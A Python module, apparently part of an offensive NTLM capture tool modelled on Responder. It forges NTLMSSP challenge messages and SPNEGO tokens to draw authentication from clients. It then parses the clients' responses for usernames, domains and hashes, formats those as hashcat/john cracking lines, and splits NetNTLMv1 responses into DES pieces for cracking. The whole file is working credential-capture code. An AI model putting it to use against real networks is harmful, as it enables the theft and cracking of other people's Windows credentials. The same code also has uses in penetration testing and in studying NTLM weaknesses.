"""NTLM message building/parsing and hash formatting. No external deps.

v1 CT-splitting logic credited to evilmog/ntlmv1-multi.
"""
import struct
import time

NTLM_SIG = b"NTLMSSP\x00"


def find_ntlm(blob):
    """Locate a raw NTLMSSP message inside a possibly SPNEGO-wrapped blob.
    Returns (type, message-bytes) or (None, None)."""
    i = blob.find(NTLM_SIG)
    if i < 0:
        return None, None
    m = blob[i:]
    typ = struct.unpack("<I", m[8:12])[0]
    return typ, m


def parse_type3(msg):
    """Parse NTLMSSP Type3 -> dict(lm, nt, domain, user, host) or None."""
    def fld(off):
        ln, _max, fo = struct.unpack("<HHI", msg[off:off + 8])
        return msg[fo:fo + ln]
    try:
        return {
            "lm": fld(12),
            "nt": fld(20),
            "domain": fld(28).decode("utf-16-le", "replace"),
            "user": fld(36).decode("utf-16-le", "replace"),
            "host": fld(44).decode("utf-16-le", "replace"),
        }
    except Exception:
        return None


def _der(n):
    return bytes([n]) if n < 0x80 else (b"\x81" + bytes([n]) if n <= 0xFF
                                        else b"\x82" + n.to_bytes(2, "big"))


def _avpair(pid, value):
    b = value if isinstance(value, bytes) else value.encode("utf-16-le")
    return struct.pack("<HH", pid, len(b)) + b


def build_type2(challenge, flags=None, domain="WORKGROUP",
                server="REDIS2RELAY", fqdn=None, no_ess=False):
    """NTLMSSP Type2 mirroring Responder's proven SMB2Session1Data layout:
    non-empty TargetName at 0x38, POPULATED target-info (nb-domain,
    nb-computer, dns-computer, dns-domain, dns-tree, timestamp, EOL) right
    after it, Version 6.3.9600. An empty target-info makes strict clients
    (Samba) reject the challenge with INVALID_PARAMETER.
    Flags: 0xE2898215 (ESS) default / 0xE2828215 with no_ess=True --
    byte-identical to Responder's ESS/NOESS OnOff values."""
    if flags is None:
        flags = 0xE2828215 if no_ess else 0xE2898215
    fqdn = fqdn or (server + "." + domain.lower() + ".local")
    tn = domain.encode("utf-16-le")                    # TargetName @ 0x38
    ts = struct.pack("<Q", int(time.time() * 10_000_000) + 116444736000000000)
    av = (_avpair(2, domain)                # MsvAvNbDomain
          + _avpair(1, server)              # MsvAvNbComputerName
          + _avpair(4, server + "." + domain.lower() + ".local")
          + _avpair(3, fqdn)                # MsvAvDnsDomainName
          + _avpair(5, fqdn)                # MsvAvDnsTreeName
          + _avpair(7, ts)                  # MsvAvTimestamp
          + struct.pack("<HH", 0, 0))       # MsvAvEOL
    ti_off = 0x38 + len(tn)
    return (NTLM_SIG + struct.pack("<I", 2)
            + struct.pack("<HHI", len(tn), len(tn), 0x38)
            + struct.pack("<I", flags)
            + challenge + b"\x00" * 8
            + struct.pack("<HHI", len(av), len(av), ti_off)
            + b"\x06\x03\x80\x25\x00\x00\x00\x0f"      # Version 6.3.9600 NTLM
            + tn + av)


def _tlv(tag, content):
    """DER TLV with computed length -- content-first, lengths can't drift."""
    return bytes([tag]) + _der(len(content)) + content


def spnego_negtokenresp(token):
    """GSS NegTokenResp for the session-setup challenge, byte-shaped like
    Responder's SMB2Session1Data: A1{30{A0{negState=accept-incomplete},
    A1{NTLMSSP-OID}, A2{OCTET STRING token}}}."""
    neg_state = b"\xa0\x03\x0a\x01\x01"
    mech = _tlv(0xA1, b"\x06" + bytes([len(NTLMSSP_OID)]) + NTLMSSP_OID)
    tok = _tlv(0xA2, _tlv(0x04, token))
    return _tlv(0xA1, _tlv(0x30, neg_state + mech + tok))


NTLMSSP_OID = b"\x2b\x06\x01\x04\x01\x82\x37\x02\x02\x0a"   # 1.3.6.1.4.1.311.2.2.10
NTLM_OID = b"\x2a\x86\x48\x86\xf7\x12\x01\x02\x02"          # 1.3.6.1.4.1.311.2.2.2


def spnego_negtokeninit():
    """GSS NegTokenInit for the NEGOTIATE sec blob:
    60{spnego-OID, A0{30{A0{30{mechOIDs}}, A3{30{A0{1b hint}}}}}}.
    mechListMIC carries the famous not_defined_in_RFC4178 hint, as
    popularized by the Windows KDC blob."""
    oids = b"".join(b"\x06" + bytes([len(m)]) + m
                    for m in (NTLMSSP_OID, NTLM_OID))
    mech_types = _tlv(0xA0, _tlv(0x30, oids))
    hint = b"not_defined_in_RFC4178@please_ignore"
    mic = _tlv(0xA3, _tlv(0x30, _tlv(0xA0, b"\x1b" + bytes([len(hint)])
                                               + hint)))
    init = _tlv(0xA0, _tlv(0x30, mech_types + mic))
    body = b"\x06\x06\x2b\x06\x01\x05\x05\x02" + init
    return _tlv(0x60, body)


def is_v2(nt):
    """NTLMv2 responses are 24+ bytes (proof+blob); v1 is exactly 24."""
    return len(nt) > 24


def format_v2(user, domain, nt, challenge):
    """hashcat -m 5600 line (john: --format=netntlmv2 same syntax)."""
    return "%s::%s:%s:%s:%s" % (
        user, domain, challenge.hex(), nt[:16].hex(), nt[16:].hex())


def format_v1(user, domain, lm, nt, challenge):
    """hashcat -m 5500 / john netntlmv3 line."""
    return "%s::%s:%s:%s:%s" % (user, domain, lm.hex(), nt.hex(),
                                challenge.hex())


def split_v1_des(nt, challenge):
    """NetNTLMv1 -> DES known-plaintext problems (evilmog/ntlmv1-multi).

    NT response = DES(k1,C)||DES(k2,C)||DES(k3,C); k1/k2 hold 7 NT-hash
    bytes each (2^56 DES each), k3 holds the last 2 (2^16, free).
    Returns (hashcat_14000_lines, ct3_hex, cracksh_line).
    """
    if len(nt) != 24:
        return [], None, None
    ch = challenge.hex()
    ct1, ct2, ct3 = nt[0:8].hex(), nt[8:16].hex(), nt[16:24].hex()
    return (["%s:%s" % (ct1, ch), "%s:%s" % (ct2, ch)],
            ct3,
            "NTHASH:%s:%s" % (nt.hex(), ch))
